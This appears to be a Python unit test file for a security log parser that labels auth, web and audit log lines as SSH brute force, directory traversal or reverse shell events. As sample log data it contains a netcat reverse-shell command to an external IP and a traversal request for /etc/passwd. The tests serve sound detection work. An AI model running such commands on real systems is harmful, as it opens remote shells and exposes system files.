import unittest

from engine.log_parser import normalise_log


class LogParserTests(unittest.TestCase):
    def test_auth_log_maps_to_bruteforce(self):
        parsed = normalise_log(
            {
                "log_type": "auth",
                "content": "Mar 30 sshd[1]: Failed password for invalid user admin from 203.0.113.44 port 22 ssh2",
                "source": "journal:ssh.service",
            },
            "lab-host",
        )

        self.assertEqual(parsed["event"], "SSH Brute Force")
        self.assertEqual(parsed["ip"], "203.0.113.44")
        self.assertEqual(parsed["dest_port"], 22)

    def test_web_log_maps_to_directory_traversal(self):
        parsed = normalise_log(
            {
                "log_type": "web",
                "content": '203.0.113.44 - - [30/Mar/2026] "GET /../../etc/passwd HTTP/1.1" 403 212',
                "source": "/var/log/apache2/access.log",
            },
            "lab-host",
        )

        self.assertEqual(parsed["event"], "Directory Traversal")
        self.assertEqual(parsed["dest_port"], 80)

    def test_audit_log_maps_to_reverse_shell(self):
        parsed = normalise_log(
            {
                "log_type": "audit",
                "content": 'type=EXECVE msg=audit(...): argc=3 a0="/bin/bash" a1="-c" a2="nc -e /bin/bash 203.0.113.44 4444"',
                "source": "/var/log/audit/audit.log",
            },
            "lab-host",
        )

        self.assertEqual(parsed["event"], "Reverse Shell")
        self.assertEqual(parsed["dest_port"], 4444)


if __name__ == "__main__":
    unittest.main()
